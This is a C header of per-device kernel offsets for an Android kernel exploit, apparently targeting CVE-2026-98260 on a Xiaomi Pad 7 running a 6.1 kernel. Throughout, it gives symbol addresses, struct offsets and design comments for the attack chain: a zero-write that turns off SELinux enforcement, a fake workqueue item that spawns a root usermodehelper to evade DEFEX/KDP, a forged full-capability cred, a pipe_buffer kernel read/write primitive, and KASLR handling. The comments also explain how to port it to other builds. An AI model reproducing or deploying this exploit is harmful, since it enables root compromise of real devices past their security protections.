/*
 * offsets.h -- kernel offsets and per-device constants for the CVE-2026-98260
 * payload.  Everything in this file is specific to ONE kernel build; the
 * payload logic in timer.c is generic.
 *
 * Device: Xiaomi Pad 7 (uke) / POCO Pad X1
 * Build : OS3.0.305.0.WOZMIXM
 * Kernel: 6.1.157-android14-11-g78a0a76cd7b7-ab15497637
 *
 * Derived from the device's boot.img/vmlinux + embedded BTF.  The A55
 * 6.1.157 SamTimer build was used as a cross-check for the 6.1 struct
 * layouts.  To port to another kernel, re-derive each group:
 *   - *_STATIC   unslid (link-time) symbol addresses from the symbol table
 *   - *_SITE     kmem_cache_alloc return addresses (matched in the kmem
 *                trace against site_static + slide; slide is 64KB-granular)
 *   - *_LOW21    the low 21 bits of a site, for the trace record match
 *   - *_OFF      struct field offsets (BTF / disasm verified)
 *   - *_ALLOC / *_BYTES / *_REQ  kmem_cache object sizes
 */
#ifndef OFFSETS_H
#define OFFSETS_H

/* Page-size assumption: the linear-map pfn math and the order-1 reclaim
 * channel both hard-code 4 KB pages.  16 KB-page devices need a port. */
#define PAGE 4096UL

/* do_timer_create+0xa8, return address of the
 * kmem_cache_alloc(posix_timers_cache, GFP_KERNEL|__GFP_ZERO) call. */
#define STATIC_TIMER_SITE 0xffffffc008193300ULL
#define TIMER_SITE_LOW21 0x193300ULL
/* posix_timers_cache object: sizeof(struct k_itimer) on this build.
 * The cache has no SLAB_HWCACHE_ALIGN, so bytes_req == bytes_alloc. */
#define TIMER_ALLOC 0x108ULL

/* cred_jar: sizeof(struct cred) (176) and the HWCACHE_ALIGN bytes_alloc. */
#define CRED_REQ 0xb0ULL
#define CRED_ALLOC 0xc0ULL

/* Link-time addresses (symtab) and BTF field offsets. */
#define SELINUX_STATE_STATIC 0xffffffc00a25b820ULL
#define PANIC_ON_WARN_STATIC 0xffffffc00a00ae0cULL

/*
 * The rb_erase zero-plant aimed at selinux_state: writing 8 zero bytes at
 * SELINUX_STATE_STATIC itself would clear "initialized" (+1) with it, and
 * the kernel then treats every SID as "before initial load_policy":
 * getpeercon() fails with EINVAL, all property sets get
 * PROP_ERROR_PERMISSION_DENIED, system_server dies on its next property
 * set and the softdog eventually panics the phone -- exactly the crash
 * loop of the first three app runs.
 *
 * Instead aim the 8-byte zero at selinux_state-7: the window covers the
 * tail bytes of the idle avc_latest_notif_update.notif_lock at -8 (4-byte
 * qspinlock + padding -- zeroing is a no-op while uncontended), plus
 * padding, plus enforcing itself.  initialized stays 1.
 */
#define SELINUX_ENFORCE_ZAP (SELINUX_STATE_STATIC - 7ULL)

/*
 * workqueue UMH injection.  A fake work_struct whose func is
 * call_usermodehelper_exec_work is linked into the idle system_unbound_wq
 * pool worklist; the kernel then spawns our helper as a legitimate root
 * usermodehelper, which avoids Samsung DEFEX entirely (no cred forgery
 * for it to catch).  Offsets verified against the Pad 7 BTF:
 *   wq->dfl_pwq 0xb0
 *   pwq->pool 0x00, pwq->wq 0x08, pwq->work_color 0x10 (dword+16),
 *   pwq->nr_in_flight 0x1c+4*color, pwq->nr_active 0x5c, max_active 0x60
 *   pool->worklist 0x28, pool->nr_idle 0x3c
 *   work->data 0x00 (pwq|color<<4|5), work->entry 0x08, work->func 0x18
 */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a00ae60ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc0080d38d4ULL
#define WQ_DFL_PWQ_OFF 0xb0
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_REFCNT_OFF 0x18
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x5c
#define PWQ_MAX_ACTIVE_OFF 0x60
#define POOL_WORKLIST_OFF 0x28
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18
/*
 * subprocess_info / completion layouts (fusion-s24u root.c, layout matches
 * this kernel's struct subprocess_info: work(48) complete path argv envp
 * wait retval init cleanup data).
 */
struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];                  /* the helper binary to exec */
    char arg[16];                    /* "--umh" */
    char uid[16];                    /* decimal client uid */
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[48]; /* work_struct: data/entry/func */
    unsigned long long complete;
    unsigned long long path;
    unsigned long long argv;
    unsigned long long envp;
    int wait;
    int retval;
    unsigned long long init;
    unsigned long long cleanup;
    unsigned long long data;
};
#define ROOT_UMH_WORK_OFF 0x400  /* fake work_struct inside the reclaimed page */
#define ROOT_UMH_DATA_OFF 0x800  /* umh_kernel_data inside the reclaimed page */
#define ROOT_UMH_PWQ_OFF 0xa00   /* fake pool_workqueue inside the page */
/*
 * The UMH helper runs /system/bin/sh on a script: the usermodehelper exec
 * must target a system-signed binary (a directly exec'ed helper from
 * /data/local/tmp can be killed by KDP/DEFEX before its first
 * instruction), while the script does the /system/bin/logcat bind-mount
 * KDP trick and the ksud late-load itself (BuSung umh_action.sh pattern).
 */
#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_UMH_ARG "/data/local/tmp/samtimer/umh_action.sh"

/*
 * Pad 7 / Xiaomi 6.1.157 does not have Samsung's DEFEX creds_fast_hash.
 * The umhpipe chain does not need it; the legacy fake-cred and umh stages
 * must skip the DEFEX gate instead of writing through address 0.
 */
#define HAVE_CREDS_FAST_HASH 0
#define CREDS_FAST_HASH_STATIC 0ULL

/* cred field offsets (6.1 layout: 4-byte usage, uid at +4). */
#define CRED_UID_OFF 0x4ULL
#define CRED_EUID_OFF 0x14ULL
#define CRED_SUID_OFF 0x0cULL
/* securebits: clearing it drops Android's SECURE_NOROOT, so an euid=0
 * exec grants the bounding-set capabilities again. */
#define CRED_SECUREBITS_OFF 0x24ULL
/* Only capability/selinux/integrity are built in and only SELinux wants a
 * cred blob, so lsm_set_blob_sizes() leaves its offset at 0. */
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U
/* Full bounding set (CAP_LAST_CAP+1 bits). */
#define FULLCAP 0x1ffffffffffULL

/* 6.1 cred layout fields used by the fake-cred overlay. */
#define CRED_CAP_INH_OFF 0x28ULL
#define CRED_CAP_PRM_OFF 0x30ULL
#define CRED_CAP_EFF_OFF 0x38ULL
#define CRED_CAP_BSET_OFF 0x40ULL
#define CRED_CAP_AMB_OFF 0x48ULL
#define CRED_SECURITY_OFF 0x78ULL
#define CRED_USER_OFF 0x80ULL
#define CRED_USER_NS_OFF 0x88ULL
#define CRED_UCOUNTS_OFF 0x90ULL
#define CRED_GROUP_INFO_OFF 0x98ULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc00a030780ULL
#define INIT_USER_NS_STATIC 0xffffffc00a0304f0ULL
#define INIT_UCOUNTS_STATIC 0xffffffc00a032008ULL
#define INIT_GROUPS_STATIC 0xffffffc00a031aa0ULL

/* task_struct::cred and dup_task_struct()'s task_struct_cachep call site. */
#define OFF_TASK_CRED 0x838ULL
#define TASK_ALLOC_LOW21 0xac148ULL
#define TASK_ALLOC_BYTES 0x12c0ULL
/* Unslid call sites (from vmlinux.elf): prepare_creds' kmem_cache_alloc
 * return address and dup_task_struct's kmem_cache_alloc_node return
 * address.  The runtime slide is 64KB-granular, so sites are matched as
 * site_static + slide. */
#define CRED_SITE_STATIC 0xffffffc0080e50d4ULL
#define TASK_SITE_STATIC 0xffffffc0080ac148ULL

/*
 * posix-cpu-timer queue leftmosts inside task_struct (task+0x7a0/0x7b8/
 * 0x7d0 are the queue roots; the walk reads the leftmost first and skips
 * a queue whose leftmost is NULL -- verified in this vmlinux).
 */
#define OFF_TQ_LEFTMOST_0 0x7a0ULL
#define OFF_TQ_LEFTMOST_1 0x7b8ULL
#define OFF_TQ_LEFTMOST_2 0x7d0ULL

/*
 * task_struct::loginuid (sessionid at +0x900).  The zombie-repair probe
 * writes here and reads it back through /proc/<pid>/loginuid, which is
 * world-readable.
 */
#define OFF_TASK_LOGINUID 0x8f8ULL

/*
 * pipe_buffer kernel read/write primitive (RiosWesley/SamTimer design):
 * one timer plant repoints pipe->bufs (pipe_inode_info+0xa8) at a fake
 * pipe_buffer whose ->page is the vmemmap struct page of the target RAM
 * page.  read() then copies kernel memory to userspace, and a CAN_MERGE
 * write() merges into it.  Constants:
 *   ANON_PIPE_BUF_OPS_STATIC  anon_pipe_buf_ops link-time address
 *   VMEMMAP_BASE              vmemmap region base (VA_BITS=39 layout)
 *   STRUCT_PAGE_SIZE          sizeof(struct page) = 0x40
 *   MEMSTART_ADDR             physical DRAM base (SM7675: 0x80000000)
 *   PIPE_INFO_BUF_OFF         pipe_inode_info::bufs
 *   PIPE_BUF_FAKE_OFF         where the fake pipe_buffer sits relative to
 *                             the rb node (buffer slot 1: pipe->tail == 1)
 */
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00910b6d0ULL
#define VMEMMAP_BASE 0xfffffffe00000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8ULL
#define PIPE_BUF_FAKE_OFF 0x28ULL

/*
 * Kernel-image physical layout: symbols in the kernel image (.data like
 * system_unbound_wq) are read through their linear-map alias, which needs
 * the *physical* load address of the image.  On this device the boot loader
 * loads the image at a fixed physical address (0xa8000000); the KASLR slide
 * observed from the timer call site is virtual-only and is NOT added to the
 * physical base.  KERNEL_PHYS_LOAD is that unslid physical address.  If a
 * device differs, the umh dry run finds the right one from
 * KERNEL_PHYS_CANDIDATES by read-only validation (the wq -> dfl_pwq ->
 * pool chain) before anything is written.
 */
#define KERNEL_VA_BASE 0xffffffc008000000ULL
/* GhostLock-derived Pad 7 candidate; the umh dry run validates it. */
#define KERNEL_PHYS_LOAD 0xa8000000ULL
/* Unslid kernel phys-base candidates for the dry-run validation loop. */
#define KERNEL_PHYS_CANDIDATES \
    0x80000000ULL, 0xa8000000ULL, 0xa0000000ULL, 0x88000000ULL, \
    0x90000000ULL, 0xb0000000ULL

/*
 * worker_pool idle accounting, for the UMH injection's "pool must be
 * idle" check (structurally: worklist list_head at 0x28 occupies 0x28..
 * 0x38, then nr_workers / nr_idle ints; validated in the umh dry run).
 */
#define POOL_NR_WORKERS_OFF 0x38
#define POOL_NR_IDLE_OFF 0x3c

#endif /* OFFSETS_H */
